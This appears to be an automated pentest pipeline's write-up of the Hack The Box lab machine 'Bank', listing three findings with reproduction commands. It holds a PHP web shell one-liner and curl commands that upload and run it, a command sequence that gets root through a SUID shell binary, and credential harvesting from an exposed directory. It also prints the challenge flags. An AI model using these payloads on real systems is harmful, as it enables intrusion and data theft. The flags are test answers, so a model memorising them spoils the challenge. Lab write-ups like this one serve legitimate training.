# Bank (HTB machine 26)

- **Difficulty** 37 (Easy), Linux
- **Started** 2026-11-26T19:42:27Z, IP `10.129.137.226`
- **ArTeX task** 65
- **User flag** `daf012826bfea6c9a6048345f9741592` — accepted
- **Root flag** `99ccfea03bbedc8388c62f568b0d5e08` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 109 blobs referencing `10.129.137.226`.
- ArTeX task `65`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Authenticated arbitrary file upload -> RCE (.htb executes as PHP) (finding #125, `arbitrary-file-upload`)
  - **high** — Custom SUID root binary /var/htb/bin/emergency spawns root shell (finding #126, `privilege-escalation`)
  - **medium** — Plaintext customer password disclosed in web-accessible /balance-transfer report (finding #127, `sensitive-data-exposure`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.137.226 (hostname bank.htb), Apache/2.4.7 (Ubuntu), PHP web app "HTB Bank". (finding #125)
- Endpoint: POST http://bank.htb/support.php (multipart form; fields title, message, fileToUpload, submitadd). (finding #125)
- Storage path: http://bank.htb/uploads/<filename> (web-accessible). (finding #125)
- Misconfiguration: .htb extension mapped to the PHP handler (server-wide / via .htaccess). (finding #125)
- Requires a valid session (HTBBankAuth cookie); the upload path itself is protected but the uploaded shell is publicly reachable. (finding #125)
- Host: 10.129.137.226 (bank.htb), Linux. (finding #126)
- Vulnerable object: /var/htb/bin/emergency — setuid root, -rwsr-xr-x root root, 112204 bytes, dated Jun 14 2017, BuildID <hex omitted>, stripped, dynamically linked 32-bit Intel 80386 ELF. (finding #126)
- Companion helper: /var/htb/emergency — 356-byte world-readable Python 2 script, mode 0755 root root, that prompts "Do you want to get a root shell?" and calls os.system("/var/htb/bin/emergency"). (finding #126)
- Precondition: any local execution context on the host; in this test, www-data obtained via the support.php file upload (/uploads/shell.htb). (finding #126)
- Pillar: local privilege escalation (setuid misconfiguration). No parameter is involved — the flaw is the file mode itself. (finding #126)
- Asset: 10.129.137.226:80, vhost bank.htb (Apache/2.4.7 (Ubuntu)). (finding #127)
- Interface: GET /balance-transfer/ (directory listing) and GET /balance-transfer/<32-hex>.acc (individual report, no auth). (finding #127)
- Data: 999 report files dated 2017-06-15 09:50, each containing a ===UserAccount=== block (Full Name, Email, Password, CreditCards, Transactions, Balance). (finding #127)
- Directly exposed account: chris@bank.htb (Christos Christopoulos), balance 8,842,803, 5 credit cards, 39 transactions. (finding #127)
- Related downstream use of this credential is documented in findings 125 (upload RCE) and 126 (SUID privesc); those are separate root causes and not re-reported here. (finding #127)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #125 (critical, `arbitrary-file-upload`) — Authenticated arbitrary file upload -> RCE (.htb executes as PHP)**
- **Enumeration / affected scope:** (1) Host: 10.129.137.226 (hostname bank.htb), Apache/2.4.7 (Ubuntu), PHP web app "HTB Bank". (2) Endpoint: POST http://bank.htb/support.php (multipart form; fields title, message, fileToUpload, submitadd). (3) Storage path: http://bank.htb/uploads/<filename> (web-accessible). (4) Misconfiguration: .htb extension mapped to the PHP handler (server-wide / via .htaccess). (5) Requires a valid session (HTBBankAuth cookie); the upload path itself is protected but the uploaded shell is publicly reachable.
- **Attack path:** The authenticated support-ticket form at http://bank.htb/support.php accepts a client-supplied file and stores it under the web root at /uploads/<filename>. The server is configured to execute any file with the .htb extension as PHP (a leftover debug setting, self-documented in an HTML comment), so an authenticated user can upload a PHP web shell named *.htb and run arbitrary OS commands as the web user www-data.
- **Key reproduction steps:** (1) Authenticate (credentials exposed via the /balance-transfer/ listing — see finding #127). The login form posts inputEmail, inputPassword, submit: curl -s --noproxy '*' -H 'Host: bank.htb' -c c.dbk -b c.dbk -D - \ 'http://10.129.137.226/login.php' # -> HTTP/1.1 302 Found, Set-Cookie: <redacted>...; location: index.php (2) Create the web shell payload: printf '<?php echo "PWN:"; system($_GET["c"]); ?>' > shell.htb (3) Upload it through the support form (file field name is fileToUpload): curl -s --noproxy '*' -H 'Host: bank.htb' -b c.dbk -D - \ 'http://10.129.137.226/support.php' # Response contains: <a href='http://bank.htb/uploads/shell.htb'>Click Here</a> (4) Execute commands through the uploaded shell (note: served from /uploads/ at the web root, not under /support/): curl -s --noproxy '*' -H 'Host: bank.htb' 'http://10.129.137.226/uploads/shell.htb?c=id' # PWN:uid=33(www-data) gid=33(www-data) groups=33(www-data) curl -s --noproxy '*' -H 'Host: bank.htb' 'http://10.129.137.226/uploads/shell.htb?c=cat%20/home/chris/user.txt'
- **Outcome / measured impact:** 1 of 1 uploaded .htb files executed as PHP (the web shell responded with command output). Multiple commands returned output live: id (uid=33(www-data) gid=33(www-data) groups=33(www-data)), ls, and cat all executed, confirming a full command channel, not a single hardcoded response. 33 bytes of user.txt (/home/chris/user.txt) read directly through the shell, proving real filesystem read as www-data. Basis: executed live against 10.129.137.226 (Apache/2.4.7 on Ubuntu) during task #65; traffic capture was not bound to this finding (auto-binding off), so reproduction is documented from recorded command output in the work trace. No defense blocked the upload or the execution.

**Finding #126 (high, `privilege-escalation`) — Custom SUID root binary /var/htb/bin/emergency spawns root shell**
- **Enumeration / affected scope:** (1) Host: 10.129.137.226 (bank.htb), Linux. (2) Vulnerable object: /var/htb/bin/emergency — setuid root, -rwsr-xr-x root root, 112204 bytes, dated Jun 14 2017, BuildID <hex omitted>, stripped, dynamically linked 32-bit Intel 80386 ELF. (3) Companion helper: /var/htb/emergency — 356-byte world-readable Python 2 script, mode 0755 root root, that prompts "Do you want to get a root shell?" and calls os.system("/var/htb/bin/emergency"). (4) Precondition: any local execution context on the host; in this test, www-data obtained via the support.php file upload (/uploads/shell.htb). (5) Pillar: local privilege escalation (setuid misconfiguration). No parameter is involved — the flaw is the file mode itself.
- **Attack path:** /var/htb/bin/emergency on 10.129.137.226 ("Bank") is a world-executable setuid-root copy of a shell (32-bit stripped ELF, mode -rwsr-xr-x root root). Any local user — here www-data reached through the support.php/.htb upload RCE — can run it and obtains a shell process with euid=0(root), which is enough to read the root-only flag /root/root.txt.
- **Key reproduction steps:** (1) Obtain local code execution as an unprivileged user (in this engagement, a PHP web shell uploaded as /uploads/shell.htb containing <?php echo "PWN:"; system($_GET["c"]); ?>, invoked as http://10.129.137.226/uploads/shell.htb?c=<cmd> with header Host: bank.htb). (2) Confirm the SUID file exists and is root-owned: find /usr /bin /sbin /opt /var /home /root /tmp /etc -perm -4000 -type f 2>/dev/null → /var/htb/bin/emergency; ls -la /var/htb/bin → -rwsr-xr-x 1 root root 112204 ... emergency. (3) Feed commands to the SUID shell on stdin (it needs stdin — running it with no input just exits): printf "id\ncat /root/root.txt\n" | /var/htb/bin/emergency Note: the second attempt in the trace with <<< "cat /root/root.txt" returned nothing — a here-string does not work in this sh context; use a pipe. (4) Observe euid=0(root) and the flag content.
- **Outcome / measured impact:** 1 of 1 exploitation attempt succeeded: piping commands into the binary yielded uid=33(www-data) gid=33(www-data) euid=0(root) groups=0(root),33(www-data). 1 of 1 root-owned file read: /root/root.txt returned <hex omitted>. SUID inventory scan over /usr /bin /sbin /opt /var /home /root /tmp /etc returned 21 SUID files, of which exactly 1 custom, non-distribution binary existed: /var/htb/bin/emergency (-rwsr-xr-x, 112204 bytes, BuildID <hex omitted>). The defense that should have blocked this — the removal of the setuid bit from a shell or use of a constrained wrapper — is absent. Proof basis: executed live against the target through the web shell (/uploads/shell.htb?c=), output captured verbatim below.

**Finding #127 (medium, `sensitive-data-exposure`) — Plaintext customer password disclosed in web-accessible /balance-transfer report**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.226:80, vhost bank.htb (Apache/2.4.7 (Ubuntu)). (2) Interface: GET /balance-transfer/ (directory listing) and GET /balance-transfer/<32-hex>.acc (individual report, no auth). (3) Data: 999 report files dated 2017-06-15 09:50, each containing a ===UserAccount=== block (Full Name, Email, Password, CreditCards, Transactions, Balance). (4) Directly exposed account: chris@bank.htb (Christos Christopoulos), balance 8,842,803, 5 credit cards, 39 transactions. (5) Related downstream use of this credential is documented in findings 125 (upload RCE) and 126 (SUID privesc); those are separate root causes and not re-reported here.
- **Attack path:** The bank.htb virtual host on 10.129.137.226 serves its generated account/balance reports through an unauthenticated Apache directory listing at /balance-transfer/. One of the 999 .acc files (<hex omitted>.acc) was written after the report generator's encryption step failed (--ERR ENCRYPT FAILED) and therefore contains the customer record in cleartext, including the password <password omitted> for chris@bank.htb. That credential authenticates successfully against login.php.
- **Key reproduction steps:** (1) Connect / confirm the vhost: curl -s --noproxy '*' -H 'Host: bank.htb' -D - http://10.129.137.226/ -o /dev/null (2) Fetch the unauthenticated directory listing and count the reports: curl -s --noproxy '*' -H 'Host: bank.htb' http://10.129.137.226/balance-transfer/ -o bt.html grep -oE 'href="[^"]+\.acc"' bt.html | wc -l → 999 (3) Identify the anomalous entry by size (all encrypted reports are 581–585 bytes; the outlier is 257 bytes). Parse the listing rows: python3 - <<'EOF' html = open('bt.html', encoding='utf-8', errors='replace').read() rows = re.findall(r'href="([^"]+\.acc)"[^<]*</a></td><td[^>]*>([^<]*)</td><td[^>]*>([^<]*)</td>', html) for size, name, date in sorted(rows, key=lambda r: int(r[2] or -1)): print(size, name, date) → smallest row: 257 <hex omitted>.acc 2017-06-15 09:50 (4) Download the anomalous report (and, for comparison, any other report): curl -s --noproxy '*' -H 'Host: bank.htb' http://10.129.137.226/balance-transfer/<hex omitted>.acc curl -s --noproxy '*' -H 'Host: bank.htb' http://10.129.137.226/balance-transfer/<hex omitted>.acc (5) Log in with the recovered credential: curl -s --noproxy '*' -H 'Host: bank.htb' -c c.dbk -b c.dbk -D - \ → HTTP/1.1 302 Found, location: index.php, Set-Cookie: <redacted>...
- **Outcome / measured impact:** Directory listing returned 999 .acc files (count: 999 from the parsed listing; listing page 253,503 bytes, HTTP/1.1 200). Size distribution of the 999 entries: 584 ×590, 585 ×298, 583 ×97, 582 ×11, 581 ×2, 257 ×1. Exactly 1 of 999 files (0.1%) is anomalous at 257 bytes; the other 998 all carry the ++OK ENCRYPT SUCCESS header. Recovery: 1 plaintext credential obtained (chris@bank.htb / <password omitted>). Authentication: 1 of 1 login attempts succeeded — HTTP/1.1 302 Found, location: index.php, Set-Cookie: <redacted>.... Proof basis: executed live against the target; artifacts are the worker's curl command output (trace steps 29426, 29433, 29440, 29446). What the defense blocked: nothing. The directory has no auth, no index page, and no per-file authorization check; the failing encryption step did not prevent publication.

### Privilege escalation

- **Finding #125 (critical) — Authenticated arbitrary file upload -> RCE (.htb executes as PHP):** The authenticated support-ticket form at http://bank.htb/support.php accepts a client-supplied file and stores it under the web root at /uploads/<filename>. The server is configured to execute any file with the .htb extension as PHP (a leftover debug setting, self-documented in an HTML comment), so an authenticated user can upload a PHP web shell named *.htb and run arbitrary OS commands as the web user www-data.
- **Finding #126 (high) — Custom SUID root binary /var/htb/bin/emergency spawns root shell:** /var/htb/bin/emergency on 10.129.137.226 ("Bank") is a world-executable setuid-root copy of a shell (32-bit stripped ELF, mode -rwsr-xr-x root root). Any local user — here www-data reached through the support.php/.htb upload RCE — can run it and obtains a shell process with euid=0(root), which is enough to read the root-only flag /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 26).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=65` has status `done`, completed `2026-11-26T19:50:59.695139+00:00`.
- Findings recorded for this task: 3 (finding IDs #125, #126, #127).

### Source references

- Queue entry: `notes/queue.json` (id 26, slug `bank-26`, state `solved`, retired `true`).
- Task record: `data/tasks/65/` (25 files; task name `HTB Bank (10.129.137.226)`).
- Local ARTEX task DB findings: #125, #126, #127.
- Captured transcripts: `data/transcripts/conv-126.jsonl`, `data/transcripts/conv-127.jsonl`, `data/transcripts/conv-128.jsonl`, `data/transcripts/exp65-planner.jsonl`, `data/transcripts/exp65-worker-i840.jsonl`, `data/transcripts/exp65-worker-i847.jsonl`, `data/transcripts/exp65-worker-i849.jsonl`, `data/transcripts/exp65-worker-i851.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 109 blobs referencing `10.129.137.226`.
- Historical ARTEX run log: `.work/logs/box-26.log` (main checkout).
